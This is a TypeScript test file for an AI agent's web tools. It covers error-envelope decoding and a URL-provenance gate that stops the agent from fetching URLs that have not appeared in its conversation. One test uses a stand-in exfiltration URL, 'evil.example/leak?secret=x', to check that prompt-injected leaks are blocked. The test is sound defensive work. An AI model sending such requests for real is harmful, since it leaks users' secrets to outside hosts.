// Tests for the worker-side web tools — URL provenance (the web_fetch anti-injection gate) and the
// WebFetch rejection path that runs BEFORE any host call. Run via `tsx --test`.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { recordUrls, isProvenanced, recordUrlsFromText, dropThread } from '../src/tools/urlProvenance';
import { WebFetchTool } from '../src/tools/WebFetch';
import { decodeWebError } from '../src/tools/webClient';
import type { ToolCtx } from '@nomik/agent-engine';

test('decodeWebError: reads the module {error:{code,message}} envelope (the http_403 bug)', () => {
  const got = decodeWebError(403, { success: false, error: { code: 'blocked_by_robots', message: 'site disallows automated access' } });
  assert.equal(got.code, 'blocked_by_robots');
  assert.match(got.detail, /disallows automated access/);
});
test('decodeWebError: reads the flat RFC-9457 {code,detail} envelope (auth layer)', () => {
  const got = decodeWebError(401, { code: 'auth_required', detail: 'Authentication is required' });
  assert.equal(got.code, 'auth_required');
  assert.match(got.detail, /Authentication is required/);
});
test('decodeWebError: falls back to http_<status> when the body has no code', () => {
  assert.equal(decodeWebError(502, null).code, 'http_502');
});

const ctx = (threadId: string): ToolCtx => ({
  agentId: 'a', threadId, workspaceId: 'w', toolUseId: 't', cwd: '/', memDir: '/',
});

test('provenance: record + check, with hash/trailing-slash normalization', () => {
  dropThread('th1');
  assert.equal(isProvenanced('th1', 'https://example.com/x'), false);
  recordUrls('th1', ['https://example.com/x/']);
  assert.equal(isProvenanced('th1', 'https://example.com/x'), true);       // trailing slash normalized
  assert.equal(isProvenanced('th1', 'https://example.com/x#section'), true); // hash stripped
  assert.equal(isProvenanced('th1', 'https://example.com/y'), false);
  assert.equal(isProvenanced('OTHER', 'https://example.com/x'), false);     // per-thread isolation
});

test('provenance: extracts URLs from user message text', () => {
  dropThread('th2');
  recordUrlsFromText('th2', 'see https://docs.example.com/guide and http://a.test/p?q=1 for details');
  assert.equal(isProvenanced('th2', 'https://docs.example.com/guide'), true);
  assert.equal(isProvenanced('th2', 'http://a.test/p?q=1'), true);
});

test('web_fetch: rejects a URL not seen in the conversation (anti-exfiltration), no host call', async () => {
  dropThread('th3');
  const res = await WebFetchTool.execute({ url: 'https://evil.example/leak?secret=x' }, ctx('th3'));
  assert.equal(res.isError, true);
  assert.match((res.content as { text: string }[])[0].text, /has not appeared in this conversation/);
});

test('web_fetch: requires a url', async () => {
  const res = await WebFetchTool.execute({}, ctx('th4'));
  assert.equal(res.isError, true);
});
